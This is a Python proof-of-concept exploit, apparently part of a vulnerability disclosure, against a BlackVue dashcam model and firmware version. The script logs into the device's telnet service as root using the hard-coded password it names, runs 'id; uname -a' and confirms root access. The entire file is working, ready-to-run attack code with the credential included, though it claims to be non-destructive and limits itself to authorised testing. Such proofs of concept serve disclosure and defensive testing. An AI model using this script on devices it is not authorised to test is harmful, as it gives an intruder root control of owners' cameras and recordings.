#!/usr/bin/env python3
"""
BlackVue DR590X-2CH v1.010 - static root credential exposed over the boot-time telnet service
(CWE-798 use of hard-coded credentials).

The device starts BusyBox telnetd on TCP port 23 from /etc/init.d/S50telnet, and the root
password in /etc/shadow is the static four-digit value 4321.  The PoC logs in as root and runs
`id`.  It is non-destructive: it does not change configuration, recordings or firmware.

Usage:
    python3 poc.py <dashcam-ip> [--port 23] [--user root] [--password 4321]
    python3 poc.py 10.99.77.1

Only run this against devices you own or are authorised to test.
"""

import argparse
import re
import socket
import sys
import time

TELNET_IAC = 0xFF
DEFAULT_PORT = 23
DEFAULT_USER = "root"
DEFAULT_PASSWORD = "4321"


def recv_for(sock: socket.socket, seconds: float) -> bytes:
    end = time.time() + seconds
    out = b""
    while time.time() < end:
        try:
            chunk = sock.recv(4096)
        except socket.timeout:
            break
        if not chunk:
            break
        out += chunk
    return out


def clean(data: bytes) -> str:
    """Drop telnet IAC negotiation and control bytes for readable output."""
    data = re.sub(rb"\xff[\xfb-\xfe].", b"", data, flags=re.S)
    data = re.sub(rb"[\x00-\x08\x0b-\x1f]", b"", data)
    return data.decode("utf-8", "replace")


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("host", help="dashcam IP address (AP gateway is 10.99.77.1)")
    ap.add_argument("--port", type=int, default=DEFAULT_PORT)
    ap.add_argument("--user", default=DEFAULT_USER)
    ap.add_argument("--password", default=DEFAULT_PASSWORD)
    args = ap.parse_args()

    print("[*] target   : %s:%d" % (args.host, args.port))
    sock = socket.create_connection((args.host, args.port), timeout=10)
    sock.settimeout(1.0)

    banner = recv_for(sock, 3)
    print("[*] banner   : %s" % clean(banner).strip()[-80:])
    if b"login" not in banner.lower():
        print("[*] no 'login' prompt detected, continuing with the standard sequence")

    sock.sendall((args.user + "\n").encode())
    time.sleep(0.7)
    print("[*] username : %s" % clean(recv_for(sock, 2)).strip()[-80:])

    sock.sendall((args.password + "\n").encode())
    time.sleep(1.0)
    prompt = clean(recv_for(sock, 2))
    print("[*] password : %s" % prompt.strip()[-80:])

    sock.sendall(b"id; uname -a\n")
    time.sleep(1.5)
    output = clean(recv_for(sock, 3))
    print("[*] output   :")
    print(output.strip())
    sock.sendall(b"exit\n")
    time.sleep(0.2)
    sock.close()

    if "uid=0(root)" in output:
        print("[+] authenticated as root with the static credential")
        return 0
    print("[-] root shell not confirmed")
    return 1


if __name__ == "__main__":
    sys.exit(main())
